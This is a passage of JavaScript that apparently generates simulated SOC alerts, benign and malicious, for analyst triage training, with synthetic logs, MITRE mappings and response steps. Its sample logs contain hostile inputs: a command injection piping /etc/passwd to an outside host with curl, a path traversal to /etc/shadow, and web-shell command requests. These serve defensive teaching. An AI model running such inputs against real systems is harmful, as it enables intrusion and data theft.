    rawLog: `{"ts":"${logTs(50)}","host":"${victimHost}","ou":"Engineering","chain":"msbuild.exe -> node.exe -> powershell.exe","script":"tools/setup-env.ps1","repo":"git@internal:platform/web.git","path_context":"project tree","recurrence":"every build","signer":"developer (internal)"}`,
    mitreId: 'T1059.001', mitreName: 'Command & Scripting Interpreter: PowerShell', mitreTactic: 'Execution',
    groundTruth: 'Benign True Positive',
    triageGuide: 'Engineering host plus project-tree paths plus internal repo plus recurrence equals build tooling. If the same chain appears on a finance workstation, escalate instead — context is the whole verdict here.',
    why: 'Build systems legitimately do what malware does (spawn interpreters, run scripts). The OU tag and the project-tree paths are the benign anchors; the same alert on a non-dev host would be a real signal.',
    actions: ['Verify the host is in the Engineering OU', 'Confirm the script lives in the project tree', 'Note the recurrence; consider a scoped rule exemption'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-av-scan-spike', 'Operations', 'EDR', 'Low', 6, (ctx) => {
    const srcIntIp = intIp(ctx)
    const dstIntIp = intIp(ctx)
    const count = rr(30,150)
    return {
    type: 'Operations', source: 'EDR', severity: 'Low',
    title: 'Antivirus full-scan I/O burst on a fleet of hosts',
    description: `${count} workstations show heavy file-read bursts from the AV engine process between 02:00 and 04:00 — the scheduled weekly full scan. Process is the managed AV, start time matches the policy, and no writes or executions occur.`,
    srcIP: srcIntIp, dstIP: intIp(ctx), srcPort: 0, dstPort: 0, protocol: 'Local',
    hostname: wsHost(ctx), username: 'SYSTEM',
    rawLog: `{"ts":"${logTs(60)}","hosts_affected":${count},"process":"AV-svc.exe (managed)","event":"scan_read_burst","rate_per_min":${rr(2000, 8000)},"window":"02:00-04:00 (policy)","writes":0,"executions":0,"policy_source":"AV console schedule"}`,
    mitreId: 'T1005', mitreName: 'Data from Local System', mitreTactic: 'Collection',
    groundTruth: 'False Positive',
    triageGuide: 'Ransomware mass-file events are WRITES; scans are READS. The read-only signature plus managed AV process plus policy window separates the scan from the attack. Verify writes are zero before closing.',
    why: 'The rule watches for mass file access (ransomware staging and stealers); a scheduled scan does mass file access legitimately. The operation type (read vs write) is the discriminator.',
    actions: ['Verify reads-only (no write or exec events)', 'Match the window against the AV console schedule', 'Tune the rule: exempt the managed AV process'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-backup-agent', 'Operations', 'EDR', 'Low', 6, (ctx) => {
    const srcIntIp = intIp(ctx)
    const dstIntIp = intIp(ctx)
    const victimHost = intHost(ctx)
    const eventCount = rr(50000,400000)
    return {
    type: 'Operations', source: 'EDR', severity: 'Low',
    title: 'Backup agent mass file access on the file server',
    description: `The backup agent on ${victimHost} touched ${eventCount} files in a ${rr(20, 60)}-minute window reading every share — the nightly backup. Reads only, agent-signed binary, matches the backup console job log.`,
    srcIP: srcIntIp, dstIP: intIp(ctx), srcPort: 0, dstPort: 0, protocol: 'Local',
    hostname: victimHost, username: 'svc-backup',
    rawLog: `{"ts":"${logTs(90)}","host":"${victimHost}","process":"backup-agent.exe (signed, console-managed)","files_touched":${eventCount},"window":"22:00-23:59","ops":"read-only","job_id":"BK-${rr(1000, 9999)}","console_match":"job completed OK"}`,
    mitreId: 'T1005', mitreName: 'Data from Local System', mitreTactic: 'Collection',
    groundTruth: 'Benign True Positive',
    triageGuide: 'Mass file access by the backup agent, reads-only, matching the console job — the exfiltration look-alike. Verify the job id exists and the process is the console-managed binary.',
    why: 'A backup job is indistinguishable from collection or staging by volume alone: it reads everything. The signed console-managed agent plus job-log match plus read-only ops form the benign fingerprint.',
    actions: ['Verify the job id in the backup console', 'Confirm read-only operations', 'Exempt the managed agent from the mass-access rule'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-remote-support', 'Operations', 'EDR', 'Low', 5, (ctx) => {
    const srcIntIp = intIp(ctx)
    const dstIntIp = intIp(ctx)
    const victimHost = wsHost(ctx)
    return {
    type: 'Operations', source: 'EDR', severity: 'Low',
    title: 'Remote support session from the helpdesk (user-initiated)',
    description: `A remote-support session started on ${victimHost} — but through the approved support console, initiated by the user via the self-service portal, technician authenticated with SSO, session recorded.`,
    srcIP: srcIntIp, dstIP: intIp(ctx), srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(30)}","host":"${victimHost}","tool":"approved support console","initiated_by":"user (self-service portal)","ticket":"SD-${rr(10000, 99999)}","technician":"${intUser(ctx, 'tech')} (SSO)","session_recorded":true,"recording_retention":"90d"}`,
    mitreId: 'T1219', mitreName: 'Remote Access Software', mitreTactic: 'Command and Control',
    groundTruth: 'Benign True Positive',
    triageGuide: 'Approved tool plus user-initiated plus recorded session — the sanctioned support flow. The recording is the audit trail; spot-check it if the session context is unusual.',
    why: 'This is the operational twin of the RMM-abuse alert: same capability, opposite legitimacy. The portal initiation, SSO technician identity, and session recording are what the attacker path lacks.',
    actions: ['Confirm the self-service ticket precedes the session', 'Verify the technician identity (SSO)', 'Close citing the ticket and recording'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-it-imaging', 'Operations', 'EDR', 'Low', 5, (ctx) => {
    const srcIntIp = intIp(ctx)
    const dstIntIp = intIp(ctx)
    const victimHost = intHost(ctx)
    return {
    type: 'Operations', source: 'EDR', severity: 'Low',
    title: 'OS deployment process mass-writing a staging host',
    description: `${victimHost} (OU Staging) shows thousands of file writes, registry changes, and service installs — the imaging system is deploying the standard image. The host is in the staging OU and the imaging service account performs it; the pattern repeats for every new laptop.`,
    srcIP: srcIntIp, dstIP: intIp(ctx), srcPort: 0, dstPort: 0, protocol: 'Local',
    hostname: victimHost, username: 'svc-imaging',
    rawLog: `{"ts":"${logTs(70)}","host":"${victimHost}","ou":"Staging","process":"SCCM Task Sequence","writes":"${rr(20000, 90000)} files + ${rr(200, 600)} services","driver_install":"standard image","operator":"svc-imaging","task_sequence":"Standard-Laptop","recurrence":"every staged device"}`,
    mitreId: 'T1562.001', mitreName: 'Impair Defenses: Disable or Modify Tools', mitreTactic: 'Defense Impairment',
    groundTruth: 'Benign True Positive',
    triageGuide: 'Staging OU plus imaging service account plus standard task sequence equals deployment. The same write pattern on a production user workstation would be critical — check the OU before closing.',
    why: 'Imaging legitimately performs what looks like mass compromise (writes, service installs, tool reconfig). The staging OU and the task-sequence lineage are the only benign anchors.',
    actions: ['Verify the host is in the Staging OU', 'Match the task sequence in the imaging console', 'Close citing the task sequence id'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-vuln-scanner-agent', 'Operations', 'NDR', 'Low', 5, (ctx) => {
    const victimHost = intHost(ctx)
    const hitCount = rr(200,900)
    return {
    type: 'Operations', source: 'NDR', severity: 'Low',
    title: 'Vulnerability-scanner agent probing the segment (scheduled)',
    description: `An internal host scanned ${hitCount} hosts on the segment — the credentialed vulnerability scanner on its Monday schedule. Source is the registered scanner appliance, scan window matches the schedule, and no exploits followed the probes.`,
    srcIP: intIp(ctx), dstIP: intIp(ctx, 'second'), srcPort: eport(), dstPort: 445, protocol: 'SMB',
    hostname: victimHost, username: 'svc-vulnscan',
    rawLog: `{"ts":"${logTs(100)}","source":"${victimHost} (registered scanner appliance)","hosts_touched":${hitCount},"ports":"top-1000 + auth checks","window":"Monday 06:00-08:00 (VM schedule)","exploitation":"none","credential_level":"domain read (configured)"}`,
    mitreId: 'T1046', mitreName: 'Network Service Discovery', mitreTactic: 'Discovery',
    groundTruth: 'Benign True Positive',
    triageGuide: 'The scanner is the classic recon look-alike. Registered appliance plus schedule match plus credentialed-but-passive checks close it; an unknown internal host doing the same is a compromise.',
    why: 'Scanning is dual-use by definition: the verdict lives in the source (registered appliance vs random workstation) and the follow-on (none vs exploits). Both are checkable.',
    actions: ['Verify the source is the registered scanner', 'Match the window to the VM schedule', 'Confirm no exploitation events followed'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-build-server-scripts', 'Operations', 'SIEM', 'Low', 5, (ctx) => {
    const victimHost = intHost(ctx)
    const hitCount = rr(50,200)
    return {
    type: 'Operations', source: 'SIEM', severity: 'Low',
    title: 'CI build server executing pipeline scripts (scheduled jobs)',
    description: `Build server ${victimHost} executed ${hitCount} script processes in the last hour — all parented by the CI runner service, all in workspace directories, all matching pipeline jobs in the CI console. The server has done this daily for months.`,
    srcIP: intIp(ctx), dstIP: extPick(ctx), srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: victimHost, username: 'svc-ci',
    rawLog: `{"ts":"${logTs(45)}","host":"${victimHost}","parent":"ci-runner-svc.exe","scripts":${hitCount},"workspace_paths":true,"pipeline_match":"build #${rr(1000, 9999)} (console)","package_sources":"internal registry mirror","history":"daily","egress":"registry mirror + internal git only"}`,
    mitreId: 'T1059', mitreName: 'Command & Scripting Interpreter', mitreTactic: 'Execution',
    groundTruth: 'Benign True Positive',
    triageGuide: 'CI runners execute scripts en masse by design — verify the pipeline ids in the console and the egress scope (internal mirror only). Script volume on a build server is baseline, not compromise.',
    why: 'The mass-execution rule targets attacker staging; a CI server is the legitimate maximal case. The runner-service parentage, workspace paths, and internal-only egress are the anchors.',
    actions: ['Verify pipeline ids exist in the CI console', 'Confirm egress limited to internal registry and git', 'Document the baseline for this server'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-password-manager', 'Operations', 'EDR', 'Low', 5, (ctx) => {
    const victimHost = wsHost(ctx)
    const hitCount = rr(200,900)
    return {
    type: 'Operations', source: 'EDR', severity: 'Low',
    title: 'Password-manager browser extension accessing credential store',
    description: `The approved password-manager extension on ${victimHost} read the browser credential store — the managed extension (in the corporate browser policy) syncing the vault. ${hitCount} reads, signed extension from the enterprise store, vault sync endpoint in the egress.`,
    srcIP: intIp(ctx), dstIP: extPick(ctx), srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(35)}","host":"${victimHost}","extension":"approved password manager (enterprise policy)","reads":${hitCount},"store":"browser Login Data","signer":"enterprise store publish","egress":"vault sync (corporate tenant)","policy_match":"extension allowlist"}`,
    mitreId: 'T1555.003', mitreName: 'Credentials from Password Stores: Credentials from Web Browsers', mitreTactic: 'Credential Access',
    groundTruth: 'Benign True Positive',
    triageGuide: 'This is the direct benign twin of the infostealer alert. The enterprise-store signature, the policy allowlist entry, and the corporate tenant sync endpoint separate them decisively.',
    why: 'Password managers do exactly what stealers do (read the browser credential store) with authorization. The extension identity in the corporate policy is the single anchor that flips the verdict.',
    actions: ['Confirm the extension is in the enterprise policy', 'Verify the sync endpoint is the corporate tenant', 'Close citing the extension policy entry'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-game-launcher', 'Operations', 'EDR', 'Low', 4, (ctx) => {
    const victimHost = intHost(ctx)
    return {
    type: 'Operations', source: 'EDR', severity: 'Low',
    title: 'Game launcher with anti-cheat driver (developer workstation)',
    description: `An Engineering-OU host loaded the anti-cheat kernel driver for a game platform — signed, from a known vendor, on a developer workstation after hours. The kernel access is the anti-cheat module doing integrity checks, not a BYOVD attack.`,
    srcIP: intIp(ctx), dstIP: extPick(ctx), srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(80)}","host":"${victimHost}","ou":"Engineering","driver":"anticheat.sys","signer":"game vendor (valid, known)","install_source":"user-installed game platform","kernel_activity":"game integrity scans","hours":"after-hours","edr_tamper":"none"}`,
    mitreId: 'T1068', mitreName: 'Exploitation for Privilege Escalation', mitreTactic: 'Privilege Escalation',
    groundTruth: 'Benign True Positive',
    triageGuide: 'A signed known-vendor anti-cheat driver differs from BYOVD by the signer and the absence of EDR tampering. It also deserves a device-policy conversation (games on a corp device) — different channel, not IR.',
    why: 'Anti-cheat is legitimate kernel software: it loads drivers and scans memory like defense tools do. The valid vendor signature and zero follow-on tampering separate it from the attack pattern.',
    actions: ['Verify the driver signature belongs to the known vendor', 'Confirm no EDR tampering followed the load', 'Refer the software install to device policy (not IR)'],
    enrichment: enrichmentFor('clean'),
    }
  }),

  // ---------------- NETWORK & WEB — ATTACK ----------------
  mk('net-tor-egress', 'Command and Control', 'NDR', 'High', 6, (ctx) => {
    const extIp = extPick(ctx)
    const dstIp = intIp(ctx)
    const victimHost = intHost(ctx)
    return {
    type: 'Command and Control', source: 'NDR', severity: 'High',
    title: 'Host egressing through the Tor network',
    description: `${victimHost} established ${rr(6, 30)} connections to known Tor relays and completed a circuit — encrypted egress with layered anonymization that policy explicitly forbids. Business use cases require an exception; there is none for this host.`,
    srcIP: dstIp, dstIP: extIp, srcPort: eport(), dstPort: 9001, protocol: 'TCP',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(10)}","src":"${dstIp}","event":"tor_circuit","relays":"${rr(3, 5)} hops","entry_guards":["${extIp}","${extIp}"],"duration_min":${rr(4, 60)},"bytes_up_mb":${rr(10, 90)},"bytes_down_mb":${rr(50, 400)},"policy":"blocked services","exception":"none on file"}`,
    mitreId: 'T1090.003', mitreName: 'Proxy: Multi-Hop Proxy', mitreTactic: 'Command and Control',
    groundTruth: 'True Positive',
    triageGuide: 'Tor on a corporate host is either policy violation or C2 cover — both need the host isolated pending review. Check the process owning the connections before deciding the track.',
    why: 'Attackers use Tor for the same reason privacy users do: endpoint anonymity. On a managed estate with no exception on file, the traffic is treated as hostile C2 until the owner explains it.',
    actions: ['Identify the process owning the Tor connections', 'Isolate the host pending that review', 'Block Tor relay and known entry IPs at the perimeter', 'Interview the user — dev tool or compromise?'],
    enrichment: enrichmentFor('tor'),
    }
  }),
  mk('net-rdp-bruteforce', 'Brute Force', 'NDR', 'High', 7, (ctx) => {
    const extIp = extPick(ctx)
    const dstIp = intIp(ctx)
    const victimHost = intHost(ctx)
    const eventCount = rr(500,8000)
    const smallCount = rr(5,30)
    const hitCount = rr(50,400)
    return {
    type: 'Brute Force', source: 'NDR', severity: 'High',
    title: 'RDP brute force against the jump host',
    description: `An external source attempted ${eventCount} RDP authentications against ${victimHost} (jump host) in ${smallCount} minutes with rotating usernames. ${rr(2, 8)} accounts show near-success patterns reaching the security layer.`,
    srcIP: extIp, dstIP: dstIp, srcPort: eport(), dstPort: 3389, protocol: 'RDP',
    hostname: victimHost, username: `${hitCount} usernames`,
    rawLog: `{"ts":"${logTs(15)}","src":"${extIp}","dst":"${dstIp}:3389","attempts":${eventCount},"window_min":${smallCount},"distinct_users":${hitCount},"nla":"reached (auth stage)","success_following":"checking","geolocation":"${pick(['CN', 'RU', 'BR'])}"}`,
    mitreId: 'T1110.001', mitreName: 'Brute Force: Password Guessing', mitreTactic: 'Credential Access',
    groundTruth: 'True Positive',
    triageGuide: 'RDP exposed to the internet is the finding behind the finding. Block the source, check for ANY success, and get the jump host behind MFA-gated access or off the public internet.',
    why: 'Internet-facing RDP gets brute-forced around the clock; the alert exists to catch the success hidden in the noise. Even without one, the exposure itself demands remediation.',
    actions: ['Block the source IP; check for successful logons from it', 'Enable NLA and MFA on the jump host', 'Rotate credentials of accounts that showed near-success', 'Consider whether RDP should be exposed at all'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('net-arp-spoof', 'Man-in-the-Middle', 'NDR', 'High', 5, (ctx) => {
    const victimHost = intHost(ctx)
    const hitCount = rr(40,400)
    return {
    type: 'Man-in-the-Middle', source: 'NDR', severity: 'High',
    title: 'ARP spoofing on the office VLAN (two hosts claiming one IP)',
    description: `Two MAC addresses are answering ARP for the default gateway on the office VLAN: the legitimate router and ${victimHost}. ${hitCount} frames from the impostor in the last 10 minutes — traffic is being lured to a workstation that will relay it (MITM) or drop it (DoS).`,
    srcIP: intIp(ctx), dstIP: '10.0.1.1', srcPort: 0, dstPort: 0, protocol: 'ARP',
    hostname: victimHost, username: 'n/a',
    rawLog: `{"ts":"${logTs(10)}","vlan":"office","arp_for":"10.0.1.1 (gateway)","legit_mac":"aa:bb:cc:00:11:22","impostor_mac":"${hex(2)}:${hex(2)}:${hex(2)}:${hex(2)}:${hex(2)}:${hex(2)}","impostor_host":"${victimHost}","frames_10min":${hitCount},"dhcp_lease":"workstation port"}`,
    mitreId: 'T1557.002', mitreName: 'Adversary-in-the-Middle: ARP Cache Poisoning', mitreTactic: 'Collection',
    groundTruth: 'True Positive',
    triageGuide: 'ARP spoofing requires LAN presence — the impostor is a connected workstation. Quarantine its switch port, check the machine for MITM tooling, and validate what traffic transited it.',
    why: 'The impostor answers that it is the gateway to harvest flows: credentials, sessions, everything unencrypted. Two MACs for one IP is a hard network fact — no benign process causes it outside testing windows.',
    actions: ['Quarantine the impostor port at the switch', 'Triage the workstation for MITM tooling', 'Check what plaintext transited (credentials, sessions)', 'Enable DHCP snooping and dynamic ARP inspection'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('net-exfil-uncommon-protocol', 'Exfiltration', 'NDR', 'High', 6, (ctx) => {
    const extIp = extPick(ctx)
    const dstIp = intIp(ctx)
    const victimHost = intHost(ctx)
    const hitCount = rr(80,900)
    const eventCount = rr(20000,900000)
    const count = rr(20,90)
    return {
    type: 'Exfiltration', source: 'NDR', severity: 'High',
    title: 'Large outbound transfer over DNS or ICMP to one external host',
    description: `${victimHost} pushed ${hitCount} MB to ${extIp} split across ${eventCount} tiny packets in ${count} minutes — protocol abuse designed to evade volume-based DLP (no session, no HTTPS, just infrastructure traffic).`,
    srcIP: dstIp, dstIP: extIp, srcPort: 0, dstPort: 53, protocol: pick(['DNS', 'ICMP']),
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(20)}","src":"${dstIp}","dst":"${extIp}","method":"${pick(['dns-txt', 'icmp-payload'])}","packets":${eventCount},"payload_mb":${hitCount},"window_min":${count},"baseline":"<1MB/day this protocol","session_layer":"none (covert channel)"}`,
    mitreId: 'T1048.003', mitreName: 'Exfiltration Over Alternative Protocol: Unencrypted Non-C2 Protocol', mitreTactic: 'Exfiltration',
    groundTruth: 'True Positive',
    triageGuide: 'Volume over an infrastructure protocol is the signature. Identify the process (tunneling tools often run as a service), sever it, and determine what left — the data type drives the incident severity.',
    why: 'DNS and ICMP are always-open channels that volume monitors under-watch: attackers chunk data into queries or echo payloads. The 100x-over-baseline jump is the tell no business process produces.',
    actions: ['Block the destination; identify the tunneling process', 'Quantify what data left (endpoint file access history)', 'Isolate the host; preserve the tool for forensics', 'Consider protocol allowlisting (response-rate limiting)'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('web-shell-upload', 'Persistence', 'WAF', 'Critical', 5, (ctx) => {
    const extIp = extPick(ctx)
    const smallCount = rr(3,20)
    return {
    type: 'Persistence', source: 'WAF', severity: 'Critical',
    title: 'Web shell uploaded and executed on the web server',
    description: `A POST to the uploads directory on www.corp.example planted ${smallCount} KB of PHP, then GETs with a cmd parameter executed system commands (whoami, net user). The upload validation was bypassed with a double extension; the shell now provides RCE.`,
    srcIP: extIp, dstIP: intIp(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'www-prod-01', username: 'iis_apppool',
    rawLog: `{"ts":"${logTs(8)}","src":"${extIp}","request":"POST /uploads/avatar/${hex(6)}.php","size_kb":${smallCount},"validation_bypass":"double extension","then":["GET ${hex(6)}.php?cmd=whoami","GET ${hex(6)}.php?cmd=net+user"],"webroot_write":"confirmed","app":"custom PHP (legacy)"}`,
    mitreId: 'T1505.003', mitreName: 'Server Software Component: Web Shell', mitreTactic: 'Persistence',
    groundTruth: 'True Positive',
    triageGuide: 'The shell is live RCE — treat the web server as fully compromised. Take it out of rotation, preserve the shell file and web logs, and check for additional shells (attackers plant several).',
    why: 'A web shell converts a file-upload flaw into permanent hands-on access: every GET with a parameter is a command. The upload-then-command pattern in one request stream is unambiguous.',
    actions: ['Remove the server from rotation; preserve evidence', 'Delete the shell; hunt the webroot for others', 'Patch the upload validation', 'Rotate credentials the app pool touched'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('web-cmd-injection', 'Execution', 'WAF', 'Critical', 6, (ctx) => {
    const extIp = extPick(ctx)
    // v68 fact-hoist: one victim-server draw — dstIP field and raw log must
    // name the same internal host the injection hit
    const victimIp = intIp(ctx)
    return {
    type: 'Execution', source: 'WAF', severity: 'Critical',
    title: 'Command injection executed on the support portal',
    description: `A request parameter on the support portal carried a semicolon-broken shell command; the response contains passwd content. Two more requests exfiltrated environment variables (DB credentials present).`,
    srcIP: extIp, dstIP: victimIp, srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'support-portal', username: 'anonymous',
    rawLog: `{"ts":"${logTs(6)}","src":"${extIp}","dst":"${victimIp}","uri":"/support/status","param":"ticket_id","payload":";cat /etc/passwd | curl -d @- https://${domPick(ctx)}","response_contains":"root:x:0:0","follow_up":[";printenv (DB creds exfiltrated)"],"waf_mode":"detect-only","app":"legacy perl CGI"}`,
    mitreId: 'T1059', mitreName: 'Command & Scripting Interpreter', mitreTactic: 'Execution',
    groundTruth: 'True Positive',
    triageGuide: 'Confirmed injection with data out: the app is compromised, not just vulnerable. Rotate the DB credentials FIRST (they are in the env dump), then patch; the attacker has the keys to the next layer.',
    why: 'The injection succeeded — response content proves execution, and the follow-up grabbed environment secrets. This is no longer a vulnerability finding; it is an active breach of the application tier.',
    actions: ['Rotate the DB and service credentials exposed in env vars', 'Take the app down for patching; preserve access logs', 'Block the exfil domain and source IP', 'Assess what data the DB credentials could reach'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('web-path-traversal', 'Collection', 'WAF', 'High', 5, (ctx) => {
    const extIp = extPick(ctx)
    const smallCount = rr(4,30)
    // v68 fact-hoist: one victim-server draw — dstIP field and raw log agree
    const victimIp = intIp(ctx)
    return {
    type: 'Collection', source: 'WAF', severity: 'High',
    title: 'Path traversal reading system files through the file service',
    description: `A traversal request on files.corp.example returned HTTP 200 with file content — ${smallCount} traversal requests followed (config files, SSH keys attempted). The download endpoint fails to normalize paths.`,
    srcIP: extIp, dstIP: victimIp, srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'files-prod', username: 'anonymous',
    rawLog: `{"ts":"${logTs(12)}","src":"${extIp}","dst":"${victimIp}","uri":"/files/../../../../../etc/shadow","status":200,"bytes":${rr(800, 3000)},"follow_up":${smallCount},"targets":["passwd","sshd_config","id_rsa (attempted)"],"normalization":"missing","auth":"none on this endpoint"}`,
    mitreId: 'T1083', mitreName: 'File and Directory Discovery', mitreTactic: 'Discovery',
    groundTruth: 'True Positive',
    triageGuide: 'A 200 on traversal means the file left the server. Assume credential exposure (password hashes; SSH keys) and rotate accordingly while the developers fix the normalization.',
    why: 'Traversal is read access without code execution — quieter, easier to miss, still a breach. The success status codes distinguish the real read from the thousands of probe attempts.',
    actions: ['Rotate credentials and keys for whatever the reads exposed', 'Fix path normalization in the download endpoint', 'Review what the same source IP accessed in total', 'Harden: serve files from a store, not the filesystem'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('web-ssrf', 'Collection', 'WAF', 'High', 5, (ctx) => ({
    type: 'Collection', source: 'WAF', severity: 'High',
    title: 'SSRF: report server made server-side fetches it should not make',
    // v63.2 content-leak fix: the BASE description states only the symptom
    // (unexpected server-side fetches from the PDF renderer). The specific
    // story (metadata creds / port scan / admin console) lives in the
    // VARIANT patches — one narrative per variant, no cross-variant tells.
    description: `The PDF-export feature on reports.corp.example performed server-side fetches the application does not document: the renderer (reports-prod) issued outbound requests from its own network position. Egress logs show where it actually went — correlate the fetch targets before assuming which service was reached.`,
    srcIP: intIp(ctx), dstIP: '169.254.169.254', srcPort: eport(), dstPort: 80, protocol: 'HTTP',
    hostname: 'reports-prod', username: 'authenticated-user',
    rawLog: `{"ts":"${logTs(9)}","feature":"PDF export","fetch_target":"http://${pick(['10.0.5.', '10.0.8.', '169.254.169.'])}${rr(2, 250)}/","initiated_by":"report template customer-logo-${hex(4)}","egress_count":${rr(2, 14)},"requester":"user (external partner login?)","allowlist":"missing"}`,
    mitreId: 'T1552.005', mitreName: 'Unsecured Credentials: Cloud Instance Metadata API', mitreTactic: 'Credential Access',
    groundTruth: 'True Positive',
    triageGuide: 'The instance role credentials are compromised — treat them as stolen keys. Invalidate sessions and keys for the role, then fix the SSRF (URL allowlist on the renderer). Check the partner login that authored the template.',
    why: 'SSRF-to-metadata is the standard cloud pivot: the renderer runs with instance credentials, so one crafted fetch leaks them. Credentials embedded in a downloaded PDF are indistinguishable from a designed export feature unless you watch the destination.',
    actions: ['Invalidate or revoke the instance role credentials', 'Add a fetch allowlist to the export renderer', 'Investigate the account that created the template', 'Scan cloud logs for use of the leaked credentials'],
    enrichment: enrichmentFor('malicious'),
  })),
  mk('net-edge-device-exploit', 'Initial Access', 'NDR', 'Critical', 4, (ctx) => {
    const extIp = extPick(ctx)
    const smallCount = rr(3,12)
    return {
    type: 'Initial Access', source: 'NDR', severity: 'Critical',
    title: 'Exploit attempt against the edge VPN appliance (known CVE)',
    description: `An external source sent ${smallCount} crafted HTTP requests to the VPN appliance management interface matching a known CVE pattern — one request returned 200 with timing anomalies (the payload landed). Config downloads from the appliance followed from an unexpected ASN.`,
    srcIP: extIp, dstIP: intIp(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'vpn-edge-01', username: 'n/a',
    rawLog: `{"ts":"${logTs(5)}","src":"${extIp}","dst":"vpn-edge-01:443","pattern":"CVE-${pick(['2024-21794', '2023-27997', '2024-3400'])}","requests":${smallCount},"one_200_with_timing_anomaly":true,"after":"config download from ${pick(['NL', 'RU'])} ASN","mgmt_interface":"internet-facing (misconfig)","vendor_advisory":"patch available, not applied"}`,
    mitreId: 'T1190', mitreName: 'Exploit Public-Facing Application', mitreTactic: 'Initial Access',
    groundTruth: 'True Positive',
    triageGuide: 'Edge-device exploitation is a network-team plus IR joint response: assume the appliance is compromised (its config holds network secrets). Isolate it, export configs for diffing, and rebuild from patched firmware — not a reboot.',
    why: 'VPN appliances are single points of both exposure and trust: the exploit lands with device-level privileges and the config holds every certificate, PSK, and account. Post-exploit config downloads are the data-leaving signature.',
    actions: ['Isolate the appliance; assume full compromise', 'Export and diff configs; rotate every secret in them', 'Rebuild on patched firmware (never trust in-place)', 'Hunt all VPN sessions since the exploit instant'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('net-login-portal-stuffing', 'Credential Access', 'WAF', 'High', 7, (ctx) => {
    const eventCount = rr(800,6000)
    const hitCount = rr(100,900)
    const count = rr(15,80)
    return {
    type: 'Credential Access', source: 'WAF', severity: 'High',
    title: 'Credential stuffing against the customer login portal',
    description: `${eventCount} login attempts on portal.corp.example from ${hitCount} rotating residential-proxy IPs in ${rr(10, 60)} minutes — ${count} SUCCESSFUL authentications with credentials from a third-party breach dump. Valid passwords and normal-looking sources equal low-and-slow stuffing.`,
    srcIP: extPick(ctx), dstIP: intIp(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'portal-prod', username: `${hitCount} customer accounts`,
    rawLog: `{"ts":"${logTs(10)}","dst":"portal.corp.example/login","attempts":${eventCount},"sources":"${hitCount} residential-proxy IPs","successes":${count},"passwords_origin":"credential dump (breach corpus)","rate_per_ip":"< 5/min (evades IP rules)","automation":"form-post pattern, no JS execution"}`,
    mitreId: 'T1110.004', mitreName: 'Brute Force: Credential Stuffing', mitreTactic: 'Credential Access',
    groundTruth: 'True Positive',
    triageGuide: 'The successes are the incident: those customers are account-takeover targets now. Force reset on every successful account, then layer bot detection (the per-IP rate is deliberately under your thresholds).',
    why: 'Stuffing works because users reuse passwords: breach-corpus credentials are tested at residential-proxy pace to look human. The success set — not the attempt volume — defines the damage.',
    actions: ['Force reset on all successful authentications', 'Notify affected customers (account takeover risk)', 'Deploy bot detection and device fingerprinting', 'Feed the credential dump into password screening'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('net-data-staging', 'Collection', 'DLP', 'High', 5, (ctx) => {
    const victimHost = intHost(ctx)
    const count = rr(2,40)
    const eventCount = rr(200,3000)
    return {
    type: 'Collection', source: 'DLP', severity: 'High',
    title: 'Data staged into an archive on an unusual internal host',
    description: `${victimHost} (a print server) accumulated ${count} GB across ${eventCount} documents in a hidden share — HR records, finance exports, and design files copied from three different file servers. Print servers do not host HR data; this is staging for exfiltration.`,
    srcIP: intIp(ctx), dstIP: intIp(ctx, 'second'), srcPort: eport(), dstPort: 445, protocol: 'SMB',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(30)}","host":"${victimHost} (role: print)","share":"print$\\\\spool (hidden)","volume_gb":${count},"files":${eventCount},"sources":["file-hr-01","file-fin-01","file-design-01"],"formats":["pdf","xlsx","zip"],"process":"scheduled task SpoolMaintenance (signed but unmanaged)","baseline_role":"print only"}`,
    mitreId: 'T1074.001', mitreName: 'Data Staged: Local Data Staging', mitreTactic: 'Collection',
    groundTruth: 'True Positive',
    triageGuide: 'Cross-server collection onto a single staging host is pre-exfiltration — the window matters. Snapshot the staging share as evidence, sever the scheduled task, and find the credential that read three file servers.',
    why: 'Attackers stage where monitoring is weakest: a print server holding HR data is role-incoherent, which is exactly why the pattern stands out. The unmanaged signed task is the automation doing the copying.',
    actions: ['Snapshot the staged data as evidence; secure the share', 'Kill and quarantine the staging task', 'Identify the credentials used for cross-server reads', 'Watch egress from this host for the exfil attempt'],
    enrichment: enrichmentFor('malicious'),
    }
  }),

  // ---------------- NETWORK & WEB — NOISE ----------------
  mk('noise-cdn-healthcheck', 'Operations', 'NDR', 'Low', 7, (ctx) => {
    const extIp = extPick(ctx)
    return {
    type: 'Operations', source: 'NDR', severity: 'Low',
    title: 'CDN health-check probing from published ranges',
